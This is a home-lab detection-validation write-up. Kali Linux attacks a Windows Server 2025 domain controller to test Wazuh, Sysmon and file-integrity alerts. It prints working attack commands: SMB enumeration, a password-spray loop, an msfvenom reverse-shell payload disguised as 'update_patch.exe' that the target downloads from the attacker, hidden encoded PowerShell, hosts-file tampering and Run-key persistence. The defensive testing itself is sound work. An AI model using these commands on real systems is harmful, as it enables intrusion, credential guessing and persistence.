# Guide 04: Offensive Testing & Detection Validation (Kali Linux -> Win-DC01)

**Date:** December 19, 2026  
**Attacker Machine:** Kali Linux (`192.168.56.101`)  
**Target Machine:** `Win-DC01` / `DC-COMPANY` (`Company.local` – `192.168.56.10`)  
**SIEM Platform:** Wazuh (with Sysmon & Real-Time FIM `syscheck`)

---

## 🎯 Objective
Simulate realistic adversary behaviors across multiple MITRE ATT&CK tactics from **Kali Linux** against **`Win-DC01`** to test, trigger, and validate **Sysmon**, **Windows Security Auditing**, and **Wazuh FIM (`syscheck`)** detection rules.

---

## 🛠️ Phase 1: Reconnaissance & SMB Enumeration (MITRE T1046 / T1135)

**Commands Executed (Kali):**
```bash
nmap -sC -sV -p 53,88,135,139,389,445,3389 192.168.56.10 -oN nmap_dc01.txt
netexec smb 192.168.56.10 -u '' -p '' --shares
```

**Findings & Defensive Controls Verified:**
* **Target Identification:** Enumerated hostname **`DC-COMPANY`**, Active Directory domain **`Company.local`**, and OS **Windows Server 2025 (Build 26100)**.
* **Hardening Controls Verified:**
  * **SMB Signing Enforced (`signing:True`):** Mitigates SMB NTLM relay attacks.
  * **SMBv1 Disabled (`SMBv1:None`):** Protects against legacy SMB exploits.
  * **Share Enumeration Blocked (`STATUS_ACCESS_DENIED`):** Prevents unauthenticated users from listing domain shares (`SYSVOL`, `NETLOGON`).
* **Security Observation (`Null Auth:True`):** SMB null session authentication succeeded (`[+] Company.local\:`) at the protocol level, generating an `ANONYMOUS LOGON` (`Logon Type 3`) network event.

<img width="1563" height="1178" alt="Screenshot 2026-12-19 220656" src="https://github.com/user-attachments/assets/d717c311-037a-46ee-b6c1-902f0c3c2fa4" />


---

## 🔐 Phase 2: Controlled SMB Password Spraying (MITRE T1110.003)

**Commands Executed (Kali):**
```bash
printf 'Password123!\nWelcome2026!\nWinter2026!\nAdmin1234\n' > passwords.txt
for p in \$(cat passwords.txt); do smbclient -L //192.168.56.10 -U "Company.local\\Administrator%\$p"; done
```

**Troubleshooting & Protocol Note:**
* Initial spray attempts with `netexec` and `hydra` (`smb://`) encountered timeouts/protocol errors due to **Windows Server 2025's** hardened SMBv3 + NTLMv2 enforcement.
* Pivoted to `smbclient`, which natively negotiates SMBv3 + NTLMv2, executing 4 controlled login attempts (`NT_STATUS_LOGON_FAILURE`) without triggering the domain account lockout threshold.

<img width="1590" height="346" alt="Screenshot 2026-12-19 220847" src="https://github.com/user-attachments/assets/7186f703-90ec-4296-a8be-8db392a27478" />

**Wazuh SIEM Detection Verified:**
* **Wazuh Rule `60122` (Level 5):** *Logon Failure - Unknown user or bad password* (4 consecutive alerts logged, capturing Windows **Event ID 4625**, `Logon Type 3`, and attacker IP `192.168.56.101`).

<img width="1699" height="728" alt="Screenshot 2026-12-19 221015" src="https://github.com/user-attachments/assets/06b836fc-b366-46b5-9edc-0559ca2f369e" />


---

## 📂 Phase 3: Payload Drop, FIM Tampering, Encoded Execution & Persistence (MITRE T1105 / T1565 / T1059.001 / T1547.001)

**Commands Executed:**
```bash
# Kali: Generate test payload & host via HTTP
msfvenom -p windows/x64/shell_reverse_tcp LHOST=192.168.56.101 LPORT=4444 -f exe -o update_patch.exe
python3 -m http.server 8000
```
```powershell
# Win-DC01: Payload drop, hosts tampering, encoded PowerShell & Run persistence
\$ip = "192.168.56.101"
\$port = "8000"
\$file = "update_patch.exe"
Invoke-WebRequest -Uri "http://\${ip}:port/{file}" -OutFile "C:\Users\Public\${file}" -UseBasicParsing
Copy-Item C:\Windows\System32\whoami.exe C:\Users\Public\test_drop.exe
Add-Content -Path "C:\Windows\System32\drivers\etc\hosts" -Value "`n192.168.56.101 internal-portal.company.local"
powershell.exe -NoP -NonI -W Hidden -Enc dwBoAG8AYQBtAGkA
reg add "HKCU\Software\Microsoft\Windows\CurrentVersion\Run" /v "UpdaterService" /t REG_SZ /d "C:\Users\Public\test_drop.exe" /f
```

**Wazuh SIEM & Endpoint Detection Verified:**
* **Endpoint Prevention:** Windows Defender immediately detected and quarantined `update_patch.exe` upon download.
* **Wazuh Rule `92207` (Level 12):** *Executable file dropped in Users\Public folder* (`Sysmon Event ID 11`).
* **Wazuh Rule `92213` (Level 15):** *Executable file dropped in folder commonly used by malware* (Critical-severity Sysmon detection).
* **Wazuh Rule `550` (Level 7):** *Integrity checksum changed* (Real-time FIM `syscheck` alert triggered by modifying `C:\Windows\System32\drivers\etc\hosts`).
* **Encoded PowerShell & Registry Persistence:** Executed Base64-encoded `whoami` (`Sysmon Event ID 1`) and verified `HKCU\...\Run` modification telemetry before restoring all modified files and registry keys during post-test cleanup.
* **Tuning Observation:** Identified `Rule 61640` (*Sysmon - Suspicious Process - explorer.exe*, Level 12) firing on benign Explorer activity—flagged as a candidate for allowlist tuning.

<img width="3397" height="1156" alt="Screenshot 2026-12-19 222451" src="https://github.com/user-attachments/assets/2d5f760f-3aab-4ac5-a99a-d4c6e3c573ef" />

---

---
**Post-Test Cleanup & Environment Restoration:**
* Removed dropped binaries (`update_patch.exe`, `test_drop.exe`) from `C:\Users\Public\` and deleted the `UpdaterService` `HKCU\...\Run` registry key.
* Reverted the `internal-portal.company.local` entry in `C:\Windows\System32\drivers\etc\hosts` (confirming a restoration `Rule 550` FIM checksum alert).
* Terminated the temporary Python HTTP listener and deleted staged payloads (`nmap_dc01.txt`, `passwords.txt`, `update_patch.exe`) on Kali Linux.
  
---

## 📝 Key Lessons Learned
1. **Defense-in-Depth Validation:** Testing against Windows Server 2025 demonstrated how enforced SMBv3/NTLMv2 signing blocks legacy attack tools, while Windows Defender + Sysmon + Wazuh FIM provide layered prevention and detection.
2. **High-Fidelity Detections Across Telemetry Sources:** Sysmon Event IDs `1` and `11` alongside real-time FIM (`syscheck`) mapped directly to high-signal Wazuh rules (`92207`, `92213`, `550`), catching payload drops in `C:\Users\Public\` and `hosts` file tampering immediately.
3. **Ongoing False-Positive Tuning:** Observing benign triggers like `Rule 61640` (`explorer.exe`) reinforced that SIEM tuning is continuous—even after initial baseline filtering.

